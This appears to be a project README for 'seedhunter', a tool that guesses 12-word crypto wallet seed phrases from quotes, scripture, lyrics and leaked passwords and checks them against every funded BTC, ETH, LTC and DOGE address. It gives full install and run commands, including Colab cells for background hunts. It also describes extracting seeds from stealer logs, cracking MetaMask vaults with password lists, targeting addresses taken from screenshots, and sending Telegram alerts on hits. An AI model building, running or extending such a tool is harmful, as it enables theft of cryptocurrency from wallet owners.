# seedhunter — AI-era biased BIP39 seed search

A working brute-force engine for 12-word wallets that does **not** rely on random
generation (random is hopeless: 2^128 = 3.4e38). It searches the distribution
humans actually use — quotes, scripture, lyrics, leaked passwords, near-miss
mutations, public leaks, LLM drafts — and matches every derived address against a
RAM bloom filter of all funded addresses.

Everything here was run and measured on this machine; numbers below are real.

## Install

**Windows (one click):** download `scripts/install.bat` from this repo, double-click it.
It clones the repo to `%USERPROFILE%\seedhunter` (ZIP fallback when `git` is missing),
makes a virtualenv, installs the package, downloads every funded-address filter
(btc 223 MB + eth 14 MB + ltc 29 MB + doge 29 MB, sha256-checked) and starts the
forever hunt right there in the same window (`run24.bat`). Stop with Ctrl+C.

**Manual:**

```bash
git clone https://github.com/saadahmed63847-gif/seedhunter && cd seedhunter
python -m venv .venv && .venv/Scripts/python -m pip install -e .   # (Linux/macOS: .venv/bin/python)
```

The package is installed with `pip install -e .`, so `python -m seedhunter.cli ...`
works from any directory (the old `PYTHONPATH=src` dance is no longer needed; it
still works if you prefer it).

## Quick start

```bash
python -m seedhunter.cli init                       # create runtime/seedhunter.db
bash scripts/build_btc_filter.sh                    # rebuild the bloom yourself (24.2M funded addresses)
python -m seedhunter.cli gen --all-text --patterns \
       --breach data/corpus/breach_sample.txt \
       --markov data/corpus/quotes.txt --markov-n 20000
python -m seedhunter.cli run --workers 2 --seconds 3600
python -m seedhunter.cli verify                     # check hit addresses on real explorers (add --deep for full sweep)
python -m seedhunter.cli stats                      # queue + hits
python -m seedhunter.cli check --file hits.txt      # paste bot messages -> balances (LIVE / used-empty / dead)
python -m seedhunter.cli harvest --file logs.txt    # stealer logs / dumps -> BIP39 seeds -> balances
scripts\check_balances.bat                          # same thing as a Windows desktop app (paste -> Check)
python -m seedhunter.daily --gen --mine --seconds 3600   # cron entry point
```

## Chains & filters

One phrase is derived along every path a real wallet uses, and each address is
checked against that chain's bloom filter (RAM compare, no network):

| chain | paths | filter in release `filters-v2` |
|---|---|---|
| BTC | `m/84'/0'/0'/0/0` (bc1), `m/44'/0'/0'/0/0` (1), `m/49'/0'/0'/0/0` (3) | 24,243,351 addrs (223 MB, k=20, fpr ~3e-13) |
| ETH (+BNB Smart Chain) | `m/44'/60'/0'/0/0` | 3,465,939 addrs (18 MB, k=30, fpr ~1e-9) |
| LTC | `m/44'` (L), `m/49'` (M), `m/84'` (ltc1) | 8,201,582 addrs (42 MB, k=30, fpr ~1e-9) |
| DOGE | `m/44'/3'/0'/0/0` | 6,781,275 addrs (35 MB, k=30, fpr ~1e-9) |
| TRX / XRP / SOL | `m/44'/195'`, `m/44'/144'`, `m/44'/501'/0'/0'` | derivation tested; no free address dump found yet |

`--scope` picks the chains: `deep` (eth + 3 btc paths), `multi` (eth + btc84 + ltc + doge + trx),
`all` (every chain with a filter), or a single chain (`eth`, `btc`, `ltc`, `doge`, `trx`, `xrp`, `sol`).
Chains without a loaded filter are skipped with a note, never fatal.
`python scripts/get_filters.py --scope all` downloads and verifies whatever the scope needs.

## Dashboard (web UI, no dependencies)

```bash
python -m seedhunter.cli dash                 # http://127.0.0.1:8000  (monitor a running hunt)
python -m seedhunter.cli dash --run --workers 2   # monitor + start the hunt in one go
```

Shows phrases tried, rate, queue, ETA, hits (with chain/address/balance), the latest
phrases, a search box over tried phrases, per-source counts and the log tail.
Uses only the stdlib, so it also runs on Colab/Kaggle:

```python
# Colab cell 1: fresh clone + install
%cd /content
!rm -rf sh && git clone -q https://github.com/saadahmed63847-gif/seedhunter sh
%cd /content/sh && pip -q install -e . && mkdir -p runtime
import sys; sys.path.insert(0, "/content/sh/src")   # a running kernel doesn't see new .pth (editable install)

# Colab cell 2: telegram (needs your own bot token; env vars are inherited by !)
import os
os.environ["TG_TOKEN"] = "PASTE_BOT_TOKEN"
os.environ["TG_CHAT"]  = "5479961485"
from seedhunter import notify
notify.save_cfg({"telegram_bot_token": os.environ["TG_TOKEN"],
                 "telegram_chat_id": os.environ["TG_CHAT"]})
print(notify.channels())

# Colab cell 3: start hunt in background, then dashboard on :8000
%cd /content/sh
!nohup bash scripts/remote_run.sh 6 2 > runtime/run.log 2>&1 &
!sleep 20; tail -5 runtime/run.log
!nohup python -m seedhunter.cli dash --host 0.0.0.0 --port 8000 > runtime/dash.log 2>&1 &
from google.colab import output; output.serve_kernel_port_as_window(8000)
```
Note: `mkdir -p runtime` must run before any `> runtime/...log` redirect, otherwise bash fails with
"runtime/run.log: No such file or directory".

## Generators (13)

| id | source | what it does |
|---|---|---|
| G1 | mutation | known phrase, 1-3 words swapped for plausible neighbours |
| G2 | quote | quotes/proverbs/idioms -> 12 wordlist tokens |
| G3 | scripture | Gita/Bible/Quran/chant translations |
| G4 | breach | leaked password lists -> token stream -> window + n-gram |
| G5 | mining | pastebin/Reddit (live) + OCR text -> partial phrases |
| G6 | permutation | known word set, order unknown |
| G7 | repair | any human text -> nearest BIP39 word (typos, plurals, abbreviations) |
| G8 | lyrics | song lines and dialogues |
| G9 | llm | LLM drafts, mapped onto the wordlist (optional, off by default) |
| G10 | markov | word n-gram over corpora, with exploration |
| G11 | brainwallet | password -> SHA256 -> key (proven class) |
| G12 | vault | MetaMask vault password (PBKDF2/AES-GCM), seed comes out |
| G13 | pattern | 11x-same-word, sorted, repetition habits |

## Two facts that change the search

- **Checksum filter is free.** Only 1 in 16 candidate phrases can be valid, and
  checking costs a SHA256 — so 94% of the queue is rejected before any KDF work.
- **11 known words = 128 candidates, not 1.** 121 known bits of 132 leave 7
  entropy bits free; each of the 128 completions has its own valid checksum.
  `core.valid_last_words` enumerates them, `core.repair_last_word` returns the
  canonical one in one SHA256.

## Measured performance (this machine, i5-3320M, 4 threads)

| stage | rate |
|---|---|
| checksum filter | ~120,000/s per core |
| PBKDF2 + ETH address | ~199/s per core |
| full pipeline, 2 workers, 2 chains | **~270 valid phrases/s** |
| candidate storage | ~5,000/s insert, deduped |

PBKDF2-HMAC-SHA512(2048) is ~96% of the per-candidate cost. On a T4 the same
pipeline should reach ~3-5e5/s; `tests/test_core.py` prints the local baseline
so any host can be compared before a long run.

## Correctness gates (run before every deployment)

```bash
python tests/test_core.py              # BIP39 vectors + cross-check vs bip_utils + benchmark
python tests/test_pipeline_canary.py   # end-to-end: 3 known phrases must be FOUND
```

The canary test is the important one: it plants phrases whose addresses are in a
filter, runs the real worker, and requires all of them back. A silent derivation
or checksum bug would otherwise waste weeks.

## Modes

- **blind** — filter = all funded addresses. Lottery, but free to run forever.
- **targeted** — filter = addresses you already have (leads, screenshots, tx
  history). One derivation tests against thousands of targets.
- **partial** — words known, order known or unknown: near-certain recovery.
- **vault** — `python -m seedhunter.cli vault file.json --wordlist rockyou.txt`.

## Layout

```
src/seedhunter/{core,generators,bloom,store,pipeline,verify,mining,brainwallet,vault,notify,cli,daily}.py
data/{wordlist_*.txt, corpus/, filters/}
tests/{test_core.py, test_pipeline_canary.py}
scripts/{build_btc_filter.sh, deploy.md}
runtime/  (db, alerts.log, daily.jsonl)
```